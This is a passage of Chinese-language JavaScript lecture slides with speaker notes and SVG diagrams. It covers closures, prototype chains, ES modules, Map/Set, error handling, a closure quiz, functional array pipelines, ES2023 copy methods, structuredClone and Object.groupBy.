閉包 (Closure) 並非特殊語法，而是詞彙作用域 (Lexical Scoping) 與一級函式自然產生的執行期現象。每個函式在建立時皆會在內部槽 [[Environment]] 記錄其誕生當下的詞彙環境參考。當外層函式 createCounter() 執行完畢並從 Call Stack 彈出後，原本應被垃圾回收的區域變數 count，因為仍被回傳的內層箭頭函式參考，故保留於 Heap 中持續存活。在經典的 for 迴圈搭配 setTimeout 範例中，var i 在整個函式僅存在單一綁定，三個非同步回呼共享同一個最終遞增至 3 的 i；反之，ES6 規範規定 for (let j = 0; ...) 會在每次迭代建立全新的詞彙環境拷貝，使每個閉包各自捕獲當次的 j 值。
-->

---
<!-- header: '4.2 函式、閉包、模組與原型物件' -->

## 4.2 視覺剖析：閉包環境捕獲與原型查找鏈

<div class="card-deck">
<div class="two-columns">
<div class="card" style="padding:14px 16px;">

### 閉包 `[[Environment]]` 堆記憶體捕獲示意圖

<div class="web-svg-box" style="padding:8px;">
<svg viewBox="0 0 460 218" width="100%" role="img" aria-label="Closure heap environment capture diagram" style="max-height:220px;display:block;">
  <rect x="10" y="10" width="204" height="82" rx="8" fill="#fef2f2" stroke="#dc2626" stroke-width="1.6" stroke-dasharray="5,3"/>
  <text x="112" y="30" text-anchor="middle" font-size="12.5" font-weight="700" fill="#991b1b">Call Stack（執行完即彈出）</text>
  <rect x="26" y="42" width="172" height="36" rx="6" fill="#ffffff" stroke="#fca5a5"/>
  <text x="112" y="65" text-anchor="middle" font-size="11.5" fill="#7f1d1d">createCounter() 幀已釋放</text>
  <rect x="234" y="10" width="216" height="196" rx="8" fill="#f0fdfa" stroke="#0d9488" stroke-width="2"/>
  <text x="342" y="30" text-anchor="middle" font-size="12.5" font-weight="700" fill="#134e4a">Memory Heap（持續存活）</text>
  <rect x="250" y="44" width="184" height="58" rx="6" fill="#ccfbf1" stroke="#0d9488"/>
  <text x="342" y="64" text-anchor="middle" font-size="12" font-weight="700" fill="#134e4a">Lexical Environment</text>
  <text x="342" y="86" text-anchor="middle" font-size="12" font-family="Fira Code, monospace" fill="#0f766e">count: 0 ➔ 1 ➔ 2</text>
  <rect x="250" y="128" width="184" height="62" rx="6" fill="#ffffff" stroke="#0284c7" stroke-width="1.6"/>
  <text x="342" y="149" text-anchor="middle" font-size="12" font-weight="700" fill="#0369a1">inc() 函式實例</text>
  <text x="342" y="171" text-anchor="middle" font-size="11" font-family="Fira Code, monospace" fill="#334155">[[Environment]] ⬆</text>
  <path d="M342 128 L342 106" stroke="#0284c7" stroke-width="2.2" fill="none"/>
  <polygon points="342,102 337,110 347,110" fill="#0284c7"/>
  <rect x="10" y="128" width="204" height="78" rx="8" fill="#fffbeb" stroke="#d97706" stroke-width="1.6"/>
  <text x="112" y="150" text-anchor="middle" font-size="12" font-weight="700" fill="#92400e">const inc = createCounter()</text>
  <text x="112" y="172" text-anchor="middle" font-size="11.5" fill="#78350f">外界無法直接改 count</text>
  <text x="112" y="191" text-anchor="middle" font-size="11.5" font-weight="700" fill="#0f766e">只能呼叫 inc() 安全遞增</text>
  <path d="M214 160 L246 160" stroke="#d97706" stroke-width="2" fill="none"/>
  <polygon points="250,160 242,155 242,165" fill="#d97706"/>
</svg>
</div>

</div>
<div class="card" style="padding:14px 16px;">

### 物件原型查找鏈 (`[[Prototype]]`) 視覺圖

<div class="web-svg-box" style="padding:8px;">
<svg viewBox="0 0 460 218" width="100%" role="img" aria-label="Prototype chain lookup diagram" style="max-height:220px;display:block;">
  <rect x="20" y="14" width="420" height="44" rx="7" fill="#ccfbf1" stroke="#0d9488" stroke-width="2"/>
  <text x="230" y="34" text-anchor="middle" font-size="12.5" font-weight="700" fill="#134e4a">task實例：own property { id: 1, title: 'Ch04' }</text>
  <text x="230" y="50" text-anchor="middle" font-size="10.5" fill="#0f766e">找不到 toggle() ➔ 沿 [[Prototype]] 向上查找</text>
  <path d="M230 58 L230 76" stroke="#0d9488" stroke-width="2" fill="none"/>
  <polygon points="230,80 225,72 235,72" fill="#0d9488"/>
  <rect x="20" y="80" width="420" height="44" rx="7" fill="#e0f2fe" stroke="#0284c7" stroke-width="1.8"/>
  <text x="230" y="100" text-anchor="middle" font-size="12.5" font-weight="700" fill="#0c4a6e">Task.prototype：toggle(), summary()</text>
  <text x="230" y="116" text-anchor="middle" font-size="10.5" fill="#0369a1">✅ 方法定義於此，所有實例共享同一份函式！</text>
  <path d="M230 124 L230 142" stroke="#0284c7" stroke-width="2" fill="none"/>
  <polygon points="230,146 225,138 235,138" fill="#0284c7"/>
  <rect x="20" y="146" width="260" height="40" rx="7" fill="#f1f5f9" stroke="#64748b" stroke-width="1.5"/>
  <text x="150" y="170" text-anchor="middle" font-size="12" font-weight="700" fill="#334155">Object.prototype (.toString)</text>
  <path d="M280 166 L332 166" stroke="#64748b" stroke-width="2" fill="none"/>
  <polygon points="336,166 328,161 328,171" fill="#64748b"/>
  <rect x="336" y="146" width="104" height="40" rx="7" fill="#fee2e2" stroke="#dc2626" stroke-width="1.5"/>
  <text x="388" y="170" text-anchor="middle" font-size="12.5" font-weight="700" fill="#991b1b">null (終點)</text>
</svg>
</div>

</div>
</div>
<div class="callout">
🔍 <strong>視覺直覺：</strong>閉包把「函式出生時的外部變數」安全留在 Heap；原型鏈則讓上千個實例共享 <code>Class.prototype</code> 上的方法，免重複配置記憶體！
</div>
</div>

<!--
這兩張架構示意圖將 JavaScript 最抽象的兩大記憶體連結機制具象化。左側閉包圖呈現「雖然外層函式 createCounter() 已經執行完畢並從 Call Stack 彈出，但只要回傳的內層函式仍被外部變數參考，V8 便會透過 [[Environment]] 內部槽讓區域變數 count 持續存活於 Memory Heap」，形成純原生資料封裝。右側原型查找鏈則揭示呼叫 task.toggle() 時的解析路徑：引擎先搜尋實例自身屬性，找不到時沿 [[Prototype]] 向上命中 Task.prototype 共享方法，最遠止於 Object.prototype 與 null 終點，這正是現代 class 語法糖背後的真實運作機制。
-->

---
<!-- header: '4.2 函式、閉包、模組與原型物件' -->

## 4.2 原生 ES Modules (`import` / `export`) 與靜態模組化

<div class="card-deck">
<div class="two-columns">
<div class="card">

### 匯出 (`export`) 與匯入 (`import`) 語法

```javascript
// store.js — 具名匯出 (Named) 與預設匯出 (Default)
export const MAX_ITEMS = 100;
export function formatScore(n) { return `${n}%`; }
export default class SprintStore { /* ... */ }
```

```javascript
// app.js — 靜態結構，瀏覽器須寫完整副檔名 .js
import SprintStore, {
  MAX_ITEMS,
  formatScore as fmt,
} from './store.js';

// 動態按需載入（Code Splitting，回傳 Promise）
const { exportPdf } = await import('./pdfExporter.js');
```

</div>
<div class="card">

### ES Modules 五大工程特性

1. **獨立模組作用域**：頂層變數不掛載於 `window`，徹底避免跨檔命名衝突。
2. **預設嚴格模式**：自動啟用 `'use strict'`，未宣告賦值立即拋錯。
3. **單例與即時綁定 (Live Bindings)**：同一模組被匯入多次只執行一次，且匯入端讀取的是匯出端變數的唯讀即時參考。
4. **靜態分析與 Tree-Shaking**：頂層 `import`/`export` 不可置於 `if` 內，讓打包工具（Vite/Rollup）安全剔除未用函式。
5. **瀏覽器 CORS 限制**：須透過本機 HTTP 伺服器（如 Live Server）開啟，不可直接雙擊 `file://`。

</div>
</div>
<div class="callout">
📌 <strong>命名建議：</strong>工具函式庫優先採用<strong>具名匯出 (Named Exports)</strong> 以利 IDE 自動補全、重構同步與 Tree-Shaking；單一核心類別再搭配 Default Export。
</div>
</div>

<!--
在 ES2015 之前，JavaScript 缺乏語言層級的模組系統，導致社群分裂為伺服器端的 CommonJS (require/module.exports) 與瀏覽器端的 AMD/IIFE 封裝。原生 ES Modules (ESM) 統一了瀏覽器與 Node.js 的標準模組規範。其核心優勢在於「靜態語法結構」：模組相依圖在程式碼實際執行前的解析階段即可完整建構，進而支援循環依賴解析、靜態型別檢查與 Tree-Shaking 死碼消除。此外，ESM 匯出的是 Live Read-Only Bindings（而非 CommonJS 的值拷貝），當匯出模組更新匯出變數時，所有匯入端都能觀察到最新值，同時禁止匯入端直接重新指派該識別字。
-->

---
<!-- header: '4.2 函式、閉包、模組與原型物件' -->

## 4.2 物件、原型鏈 (`[[Prototype]]`) 與現代 `class`

<div class="card-deck">
<div class="two-columns">
<div class="card" style="padding:14px 16px;">

### 原型鏈查找機制 (Prototype Chain)

<div class="web-svg-box" style="padding:8px;">
<svg viewBox="0 0 470 148" width="100%" role="img" aria-label="JavaScript 原型鏈查找示意圖：task 實例指向 Task.prototype 再指向 Object.prototype 最後為 null" style="max-height:152px;display:block;">
  <rect x="8" y="24" width="122" height="96" rx="8" fill="#f0fdfa" stroke="#0d9488" stroke-width="2"/>
  <text x="69" y="46" text-anchor="middle" font-size="12.5" font-weight="700" fill="#134e4a">task (實例)</text>
  <text x="69" y="68" text-anchor="middle" font-size="11" fill="#334155">title: 'DOM'</text>
  <text x="69" y="86" text-anchor="middle" font-size="11" fill="#334155">#secret: 42</text>
  <text x="69" y="106" text-anchor="middle" font-size="10.5" fill="#0f766e">[[Prototype]] ➔</text>

  <rect x="154" y="24" width="136" height="96" rx="8" fill="#eff6ff" stroke="#0284c7" stroke-width="2"/>
  <text x="222" y="46" text-anchor="middle" font-size="12.5" font-weight="700" fill="#0c4a6e">Task.prototype</text>
  <text x="222" y="68" text-anchor="middle" font-size="11" fill="#334155">summary()</text>
  <text x="222" y="86" text-anchor="middle" font-size="11" fill="#334155">constructor: Task</text>
  <text x="222" y="106" text-anchor="middle" font-size="10.5" fill="#0369a1">[[Prototype]] ➔</text>

  <rect x="314" y="24" width="104" height="96" rx="8" fill="#fffbeb" stroke="#d97706" stroke-width="2"/>
  <text x="366" y="46" text-anchor="middle" font-size="11.5" font-weight="700" fill="#92400e">Object.proto</text>
  <text x="366" y="68" text-anchor="middle" font-size="11" fill="#334155">toString()</text>
  <text x="366" y="86" text-anchor="middle" font-size="11" fill="#334155">valueOf()</text>
  <text x="366" y="106" text-anchor="middle" font-size="10.5" fill="#b45309">[[Proto]] ➔</text>

  <text x="444" y="76" text-anchor="middle" font-size="13" font-weight="700" fill="#dc2626">null</text>
  <path d="M130 72 L152 72 M290 72 L312 72 M418 72 L428 72" stroke="#475569" stroke-width="2"/>
</svg>
</div>

- 存取 `task.summary()` 時若實例自身不存在，引擎自動沿 `[[Prototype]]` 鏈向上委派查找，至 `null` 為止回傳 `undefined`。
- **安全自有屬性檢查**：一律用 ES2022 `Object.hasOwn(obj, key)` 取代 `obj.hasOwnProperty(key)`。

</div>
<div class="card">

### 現代 `class`、`#private` 欄位與 `static`

```javascript
class Task {
  #secretToken; // 真正語言層級私有欄位（外部存取拋 SyntaxError）
  static count = 0;

  constructor(title, token) {
    this.title = title;
    this.#secretToken = token;
    Task.count += 1;
  }

  summary() { return `${this.title} (#${Task.count})`; }
  static isTask(x) { return x instanceof Task; }
}

const t = new Task('Learn Prototypes', 'xyz');
Object.hasOwn(t, 'title');     // true（自身屬性）
Object.hasOwn(t, 'summary');   // false（定義在 Task.prototype）
```

</div>
</div>
<div class="callout">
⚠️ <strong>切忌汙染內建原型：</strong>嚴禁修改 <code>Array.prototype</code> 或 <code>Object.prototype</code>（Monkey Patching），以免破壞第三方套件或未來 ECMAScript 新方法。
</div>
</div>

<!--
與 Java 或 C++ 基於類別複製的傳統物件導向不同，JavaScript 採用原型委派 (Prototypal Delegation) 模型。ES6 的 class 語法本質上是建構函式與原型鏈的語法糖（搭配強制 new 呼叫與嚴格模式），所有類別方法皆定義於 ClassName.prototype 上由全體實例共享，節省記憶體空間。ES2022 正式引入以井字號前綴的真正私有欄位 (#private fields) 與私有方法，由引擎在語法層級強制封裝，無法透過 Object.keys() 或反射竊取；同時引入 Object.hasOwn(obj, prop) 靜態方法，安全處理無原型物件 (Object.create(null)) 與覆寫過 hasOwnProperty 屬性的物件。
-->

---
<!-- header: '4.2 函式、閉包、模組與原型物件' -->

## 4.2 現代集合結構：`Map` 與 `Set` vs 一般物件與陣列

<div class="card-deck">
<div class="two-columns">
<div class="card">

### `Map` vs 一般物件 (`Plain Object`)

| 比較項目 | `Map` (動態鍵值查表 ✅) | Plain Object `{}` |
| :--- | :--- | :--- |
| **鍵值型別** | **任意型別**（物件、DOM、數值） | 僅字串或 `Symbol` |
| **原型鍵衝突** | **零風險**（無 `toString` 碰撞） | 具 `Object.prototype` 鍵 |
| **取得大小** | `map.size` (`O(1)`) | `Object.keys(o).length` (`O(N)`) |
| **高頻增刪** | 引擎針對雜湊表最佳化 | 易破壞隱藏類別 (Hidden Class) |
| **JSON 序列化** | 須轉 `Object.fromEntries(m)` | 直接 `JSON.stringify(o)` ✅ |

```javascript
const cache = new Map();
cache.set(domButton, { clicks: 0 }); // DOM 節點直接當鍵！
cache.get(domButton).clicks += 1;
```

</div>
<div class="card">

### `Set` 唯一值集合與 ES2025 集合運算

```javascript
// 1. O(1) 成員檢測 + 單行陣列去重（保留插入順序）
const tags = ['js', 'dom', 'js', 'async', 'dom'];
const uniqueTags = [...new Set(tags)]; // ['js', 'dom', 'async']

const allowed = new Set(['todo', 'doing', 'done']);
allowed.has('done'); // O(1)，大幅優於 Array.includes() 的 O(N)

// 2. 現代原生 Set 數學運算 (Baseline 2024+)
const a = new Set(['es6', 'dom', 'async']);
const b = new Set(['dom', 'react']);
a.intersection(b); // Set {'dom'}
a.union(b);        // Set {'es6', 'dom', 'async', 'react'}
a.difference(b);   // Set {'es6', 'async'}
```

- **記憶體防洩漏**：若需以物件或 DOM 節點為鍵且希望隨物件銷毀自動回收，可改用 `WeakMap` / `WeakSet`。

</div>
</div>
<div class="callout">
🎯 <strong>資料結構選型原則：</strong>固定欄位結構與 JSON 傳輸用<strong>純物件 <code>{}</code></strong>；動態增刪字典或非字串鍵用 <strong><code>Map</code></strong>；唯一值查表與去重一律用 <strong><code>Set</code></strong>。
</div>
</div>

<!--
早年 JavaScript 開發者被迫將普通物件 {} 充當雜湊表、將陣列充當集合，導致三項隱患：(1) 所有鍵名會被強制轉為字串，造成數字 1 與字串 '1' 碰撞，且容易與 prototype 屬性（如 constructor、__proto__）衝突引發原型汙染；(2) 頻繁新增與刪除物件屬性會使 V8 引擎的 Hidden Class 退化為慢速字典模式；(3) 陣列查重與 members.includes() 屬 O(N) 線性掃描。ES6 引入的 Map 與 Set 底層採用雜湊表實作，提供均攤 O(1) 的查找、新增與刪除效能，並嚴格保證依插入順序迭代。WeakMap 則持有弱參考，適合在不修改 DOM 節點屬性的前提下附加私有中繼資料且不造成記憶體洩漏。
-->

---
<!-- header: '4.2 函式、閉包、模組與原型物件' -->

## 4.2 防禦性錯誤處理：`try/catch/finally`、自訂錯誤與 `{ cause }`

<div class="card-deck">
<div class="two-columns">
<div class="card">

### 結構化例外與自訂 `Error` 子類別

```javascript
class HttpError extends Error {
  constructor(status, url, options) {
    super(`HTTP ${status} on ${url}`, options);
    this.name = 'HttpError';
    this.status = status;
  }
}

try {
  renderData(parsePayload(raw));
} catch (err) {
  if (err instanceof HttpError && err.status === 404) {
    showNotFoundBanner();
  } else { throw err; } // 無法處理之錯誤往上重新拋出
} finally {
  hideLoadingSpinner(); // 成敗皆必執行清理
}
```

</div>
<div class="card">

### ES2022 錯誤鏈結 (`Error Cause`)

```javascript
async function loadUserProfile(id) {
  try {
    return await fetchJson(`/api/users/${id}`);
  } catch (networkErr) {
    // 保留底層原始例外堆疊，同時加上領域語意訊息
    throw new Error(`無法載入使用者 #${id} 資料`, {
      cause: networkErr,
    });
  }
}
```

- **為什麼需要 `{ cause }`？**
  - 對外呈現清楚的高層業務錯誤訊息，除錯時仍可透過 `err.cause` 一路追溯至最底層的 `TypeError` 或 `TimeoutError`。
- **嚴禁空 `catch {}` 吞噬錯誤**：除非明確實作降級回復（例如 `localStorage` 讀取失敗退回預設資料）。

</div>
</div>
<div class="callout">
🛡️ <strong>容錯設計準則：</strong>區分<strong>可預期錯誤</strong>（網路逾時、404、格式無效 ➔ 友善 UI 降級）與<strong>程式缺陷</strong>（<code>TypeError</code> ➔ 記錄並快速暴露修復）。
</div>
</div>

<!--
完善的錯誤處理區分了玩具範例與生產級前端應用。JavaScript 的 try / catch / finally 區塊保證 finally 無論是否拋出例外或提前 return 皆會執行，最適合釋放鎖定狀態、關閉載入動畫或中止資源。透過繼承內建 Error 類別建立領域專屬例外（如 HttpError、ValidationError），呼叫端即可利用 instanceof 精準分流處理邏輯，而不必脆弱地比對錯誤字串。ES2022 引入的 Error Cause 選項 (new Error(msg, { cause: err })) 則解決了多層抽象包裝例外時「原始堆疊追蹤遺失」的長期痛點，讓工程團隊兼具使用者友善訊息與完整根因診斷能力。
-->

---
<!-- header: '4.2 函式、閉包、模組與原型物件' -->

## 概念核對問答 (CCQ 2)

<div class="ccq-columns">
<div class="ccq-text">

檢視下方結合閉包、`Map` 與箭頭函式的程式碼，下列哪一項敘述<strong>正確</strong>？

```javascript
function makeTracker(prefix) {
  const hits = new Map();
  return {
    log: (key) => {
      const next = (hits.get(key) ?? 0) + 1;
      hits.set(key, next);
      return `${prefix}:${next}`;
    },
  };
}
const t = makeTracker('UI');
console.log(t.log('btn'), t.log('btn'), t.hits);
```

- **A.** 輸出 `'UI:1' 'UI:1' Map(1)`，因為每次呼叫 `t.log()` 都會重新建立 `hits` 且 `t.hits` 可直接讀取。
- **B.** 輸出 `'UI:1' 'UI:2' undefined`，因為 `log` 透過閉包持續保有私有 `hits` 參考，而 `t` 本身沒有 `hits` 屬性。
- **C.** 執行時拋出 `TypeError`，因為箭頭函式無法在詞彙作用域內讀取外層宣告的 `const` 區域變數。
- **D.** 輸出 `'UI:NaN' 'UI:NaN' undefined`，因為 `hits.get('btn')` 首次回傳 `undefined`，而 `??` 會回傳 `NaN`。

</div>
<div class="ccq-logo">
<div class="ccq-badge-card">
<div class="ccq-badge-icon">🔐</div>
<strong>CCQ 2</strong><br>
閉包狀態保存<br>
<code>Map</code> 查表<br>
詞彙封裝特性
</div>
</div>
</div>

<!--
本題測驗學生是否理解閉包封裝、Map 查表與空值合併運算子的綜合行為。當呼叫 makeTracker('UI') 時，會在 Heap 建立一組專屬詞彙環境，包含 prefix ('UI') 與私有 Map 實例 hits。回傳的物件僅暴露 log 箭頭函式，並未將 hits 掛載為物件屬性，因此外部存取 t.hits 為 undefined（達成真正資料隱藏）。首次呼叫 t.log('btn') 時 hits.get('btn') 為 undefined，經 ?? 0 轉為 0 再加 1 存入 Map，回傳 'UI:1'；第二次呼叫因閉包持續保留同一個 hits 實例，讀取到 1 再加 1 存入並回傳 'UI:2'。正確答案為 B。
-->

---
<!-- _class: lead -->
<!-- header: '4.3 函數式資料管線與現代原語' -->

# 4.3 函數式資料管線與現代內建原語
### Functional Data Pipelines, Immutability & Modern Web Primitives

> 優先善用 ECMAScript 與瀏覽器原生原語，寫出無副作用、零冗餘相依套件的資料轉換程式。

<!--
本節為第四章第三單元（第 19 至 25 頁），聚焦現代前端資料處理與不可變架構：先統整高階陣列管線方法，進而說明為何不可變設計能防止狀態污染並銜接現代前端框架，接著深入 ES2023 陣列複製方法、原生深拷貝 structuredClone()、ES2024 Object.groupBy() / Map.groupBy()、URL 與 URLSearchParams，以及國際化 Intl 與二進位編碼 TextEncoder/TextDecoder 原語，最後以 CCQ 3 進行檢核。
-->

---
<!-- header: '4.3 函數式資料管線與現代原語' -->

## 4.3 高階陣列資料管線：`map`、`filter`、`reduce` 與查詢家族

<div class="card-deck">
<div class="two-columns-64">
<div class="card">

### 宣告式資料管線取代命令式 `for` 迴圈

```javascript
const tasks = [
  { id: 1, title: 'ES6',  tags: ['core'], pri: 5, done: true },
  { id: 2, title: 'DOM',  tags: ['ui', 'sec'], pri: 4, done: false },
  { id: 3, title: 'XSS',  tags: ['sec'], pri: 5, done: true },
];

// 1. filter 篩選 + map 投影（皆回傳新陣列，零副作用）
const urgentTitles = tasks
  .filter((t) => !t.done && t.pri >= 4)
  .map((t) => `[P${t.pri}] ${t.title}`);

// 2. reduce 聚合純量（務必提供初始值 0！）
const totalPri = tasks.reduce((sum, t) => sum + t.pri, 0);

// 3. flatMap 展開巢狀陣列 + findLast 反向搜尋
const allTags = tasks.flatMap((t) => t.tags);
const latestDone = tasks.findLast((t) => t.done); // id: 3
```

</div>
<div class="card">

### 常用高階方法職責速查

| 方法 | 回傳結果 | 典型用途 |
| :--- | :--- | :--- |
| `filter()` | 新陣列 (`≤ N`) | 條件篩選、搜尋過濾 |
| `map()` | 新陣列 (`= N`) | 結構轉換、建構節點 |
| `reduce()` | 單一聚合值 | 加總、統計計算 |
| `find()` / `findLast()` | 首筆 / 末筆元素 | 依 ID 或狀態查詢 |
| `some()` / `every()` | `boolean` (短路) | 存在性與全體驗證 |
| `flatMap()` | 攤平一層新陣列 | 收集所有標籤／子項 |

- **純函式原則**：回呼內部不修改外部變數與原陣列，確保每次輸入對應唯一可預測輸出。

</div>
</div>
<div class="callout">
💡 <strong>效能與語意提示：</strong>只需判斷「是否存在至少一筆符合」時用 <code>some()</code>（找到立即短路停止），切勿先跑完 <code>filter(...).length &gt; 0</code>！
</div>
</div>

<!--
函式程式設計 (Functional Programming) 風格已成為現代前端資料處理的主流典範。相較於命令式 for 迴圈需要手動維護索引、邊界條件與外部累加陣列，宣告式管線直接表達資料流的意圖（篩選、投影、攤平、摺疊）。ES2019 的 flatMap() 將 map 與單層 flat 合併為單次走訪；ES2023 的 findLast() 與 findLastIndex() 則免除開發者為了找最後一筆紀錄而先複製反轉整條陣列的浪費。使用 reduce() 時務必傳入明確初始值，避免空陣列呼叫時直接拋出 TypeError；若需求僅是依鍵值分組，現代標準已提供更清晰的 Object.groupBy()。
-->

---
<!-- header: '4.3 函數式資料管線與現代原語' -->

## 互動實驗室：不可變資料管線 (`filter` ➔ `map` ➔ `reduce`) 演練器

<div class="web-lab-stage" id="ch04-pipe-lab">
<div class="web-lab-toolbar">
  <button type="button" class="web-lab-btn is-active" data-pipe-filter="all">全部類別 (All 4)</button>
  <button type="button" class="web-lab-btn" data-pipe-filter="todo">只留未完成 (Todo)</button>
  <button type="button" class="web-lab-btn" data-pipe-filter="done">只留已完成 (Done)</button>
  <button type="button" class="web-lab-btn" data-pipe-bonus="0">+0 分</button>
  <button type="button" class="web-lab-btn is-active" data-pipe-bonus="10">⚡ map 加權 (+10 分)</button>
</div>
<div class="web-lab-grid-55">
<div class="web-lab-panel">
  <h3>1. 原始不可變陣列 vs. 即時資料流管線</h3>
  <div style="font-size:12.5px;font-weight:700;color:#475569;">🔒 原始陣列 <code>tasks</code>（永遠不被 <code>.push()</code> / <code>.sort()</code> 變異）：</div>
  <div class="web-lab-console" data-pipe-src style="min-height:66px;"></div>
  <div style="font-size:12.5px;font-weight:700;color:#0f766e;">Step 1 <code>.filter(...)</code> 篩選結果：</div>
  <div class="el-queue-box" data-pipe-filtered></div>
  <div style="font-size:12.5px;font-weight:700;color:#6d28d9;">Step 2 <code>.map(...)</code> 投影分數陣列：</div>
  <div class="el-queue-box" data-pipe-mapped></div>
</div>
<div class="web-lab-panel">
  <h3>2. <code>reduce()</code> 彙總結果與實際執行程式碼</h3>
  <div class="sel-meta-row" style="display:flex;gap:8px;flex-wrap:wrap;">
    <span class="web-lab-badge" data-pipe-count>命中 4 筆</span>
    <span class="web-lab-badge is-warn" data-pipe-sum>總分 reduce = 360</span>
  </div>
  <div class="web-lab-console" data-pipe-code style="min-height:142px;"></div>
  <div class="callout" style="font-size:13.5px;padding:8px 12px;margin-top:auto;">
    💡 觀察重點：每次切換篩選或加權，<code>filter ➔ map ➔ reduce</code> 都產生<strong>全新資料視圖</strong>，原始 <code>tasks</code> 陣列元素與分數始終維持原樣不變！
  </div>
</div>
</div>
</div>

<!--
本互動演練器直觀展示函數式資料管線「單向純運算、零副作用」的運作邏輯。學生可即時切換 filter 篩選條件（全部、未完成、已完成）與 map 加權分數轉換（+0 或 +10 分），同步檢視資料流依序通過 .filter() 過濾、.map() 一對一投影與 .reduce() 摺疊累加的每一階中間態輸出。更重要的是，上方原始 tasks 陣列始終保持不可變（Immutability），驗證這正是為 Ch05 React 衍生狀態推導與 Vue computed 屬性奠基的純函式思維。
-->

---
<!-- header: '4.3 函數式資料管線與現代原語' -->

## 4.3 為何重視不可變性 (Immutability)？ES2023 複製方法

<div class="card-deck">
<div class="two-columns">
<div class="card">

### 就地變異 (Mutating) vs ES2023 複製方法

| 舊式（直接破壞原陣列 ⚠️） | ES2023 不可變方法（回傳新陣列 ✅） |
| :--- | :--- |
| `arr.sort(cmp)` | `arr.toSorted(cmp)` |
| `arr.reverse()` | `arr.toReversed()` |
| `arr.splice(i, n, ...x)` | `arr.toSpliced(i, n, ...x)` |
| `arr[i] = val` | `arr.with(i, val)` (支援負索引 `-1`) |

```javascript
// 原陣列 tasks 完好無缺，免除 [...tasks].sort() 樣板碼
const byPri = tasks.toSorted((a, b) => b.pri - a.pri);
const reversed = tasks.toReversed();
const updated = tasks.with(0, { ...tasks[0], done: true });
const removed = tasks.toSpliced(1, 1); // 不可變刪除索引 1
```

</div>
<div class="card">

### 不可變設計的三大工程價值

1. **消滅遠距副作用臭蟲**：多個畫面區塊共享同一份陣列時，排序或篩選絕不會意外打亂原始清單順序。
2. **免費獲得 Undo / Redo 能力**：歷史狀態僅需保留舊參考快照，回溯時直接切換指標即可。
3. **銜接 Ch05 現代前端框架 (React / Vue)**：
   - 框架仰賴 <strong>`Object.is(prevState, nextState)` 參考比對</strong>決定是否重新渲染。
   - 若直接 `tasks.sort()` 就地變異，參考位址相同，React 將誤判「資料未變」而拒絕更新畫面！

</div>
</div>
<div class="callout">
⚠️ <strong>經典地雷：</strong><code>[10, 2, 1].toSorted()</code> 不傳比較函式時預設依 <strong>UTF-16 字串字典序</strong>排成 <code>[1, 10, 2]</code>！數值排序務必提供 <code>(a, b) =&gt; a - b</code>。
</div>
</div>

<!--
不可變性 (Immutability) 是現代前端狀態管理的核心設計原則。過去 Array.prototype.sort、reverse 與 splice 均為就地變異操作，不僅會在未察覺下破壞呼叫端資料，進入 React 等宣告式 UI 框架後更會直接導致變更偵測失效（因為狀態物件參考未變）。ES2023「Change Array by Copy」標準一次補齊了 toSorted、toReversed、toSpliced 與 with 四大無變異方法，其中 with(index, value) 支援負數索引（如 -1 代表末項），且四者皆與傳統方法一樣屬淺層陣列複製（新陣列容器、原元素物件參考）。此外須特別提醒數字排序必須傳遞數值比較函式，以避開預設字串排序陷阱。
-->

---
<!-- header: '4.3 函數式資料管線與現代原語' -->

## 4.3 原生深拷貝：`structuredClone()` vs JSON 往返轉換

<div class="card-deck">
<div class="two-columns">
<div class="card">

### 為什麼淘汰 `JSON.parse(JSON.stringify(x))`？

| 測試資料型別 | `JSON` 往返轉換 | `structuredClone()` ✅ |
| :--- | :---: | :---: |
| `Date` 物件 | 退化為 ISO 字串 ❌ | 完整保留 `Date` ✅ |
| `Map` / `Set` / `RegExp` | 變成空物件 `{}` ❌ | 完整保留結構 ✅ |
| `undefined` / `NaN` | 屬性消失或變 `null` ❌ | 完整保留 ✅ |
| 循環參考物件 | 拋 `TypeError` 崩潰 ❌ | 正確重建循環圖 ✅ |
| `ArrayBuffer` / `Blob` | 遺失二進位資料 ❌ | 支援複製與轉移 ✅ |

```javascript
const state = { at: new Date(), tags: new Set(['js']), self: null };
state.self = state; // 循環參考
const snapshot = structuredClone(state); // ✅ 零錯誤深拷貝
```

</div>
<div class="card">

### 認識 `structuredClone()` 的適用邊界

以下非序列化資料無法複製，呼叫時會拋出 **`DataCloneError` (`DOMException`)**：

- ❌ **函式 (`Function`)** 與方法（含箭頭函式）
- ❌ **DOM 節點**（如 `HTMLElement`、`Event`）
- ❌ **`Symbol`、`Promise`、`Proxy`、`WeakMap`**
- ⚠️ **類別原型鏈**：自訂 `class` 實例複製後會退化為一般純物件，並遺失 `#private` 欄位與 getter/setter。

```javascript
// 最佳實務：純資料狀態 (Plain Data) 安心用 structuredClone()
const undoStack = [];
undoStack.push(structuredClone(sprintState));
```

</div>
</div>
<div class="callout">
💡 <strong>工程心智模型：</strong>將應用程式狀態設計為「<strong>純資料物件 + 陣列 + Date/Map/Set</strong>」（不混雜函式與 DOM 節點），即可無痛享有 <code>structuredClone()</code> 快照與 <code>localStorage</code> 持久化能力。
</div>
</div>

<!--
當物件具有多層巢狀結構時，展開運算子 ({ ...obj }) 僅能做單層淺拷貝，若需要完整隔離的歷史快照（如 Undo/Redo 堆疊或 Web Worker 訊息傳遞），就必須進行深拷貝 (Deep Clone)。過去開發者常以 JSON.parse(JSON.stringify(obj)) 充當權宜之計，卻會造成 Date 變成字串、Map/Set/RegExp 清空為 {}、undefined 欄位遭靜默刪除，遇到循環參考更直接當機。HTML Living Standard 提供的全域函式 structuredClone() 採用與 postMessage 相同的 Structured Clone Algorithm，完整保留上述內建型別與循環圖結構；同時開發者亦須清楚其無法複製函式、DOM 節點與自訂原型鏈之規格邊界。
-->

---
<!-- header: '4.3 函數式資料管線與現代原語' -->

## 4.3 集合分組與網址解析：`Object.groupBy()` 與 `URLSearchParams`

<div class="card-deck">
<div class="two-columns">
<div class="card">

### ES2024 集合分組：`Object.groupBy()` / `Map.groupBy()`

```javascript
// 1. 單行依字串鍵分組，淘汰冗長手寫 reduce 累加器
const byCat = Object.groupBy(tasks, (t) => t.cat);
const domItems = byCat['dom'] ?? [];

// ⚠️ 回傳 null-prototype 物件，杜絕原型鍵衝突！
Object.hasOwn(byCat, 'dom'); // ✅ 正確
// byCat.hasOwnProperty('dom'); // ❌ TypeError!

// 2. 若分組鍵為物件參考、布林值或數值，改用 Map.groupBy()
const byStatus = Map.groupBy(tasks, (t) => t.done);
byStatus.get(true); // 直接以布林鍵讀取已完成陣列
```

</div>
<div class="card">

### 現代網址處理：`URL` + `URLSearchParams`

```javascript
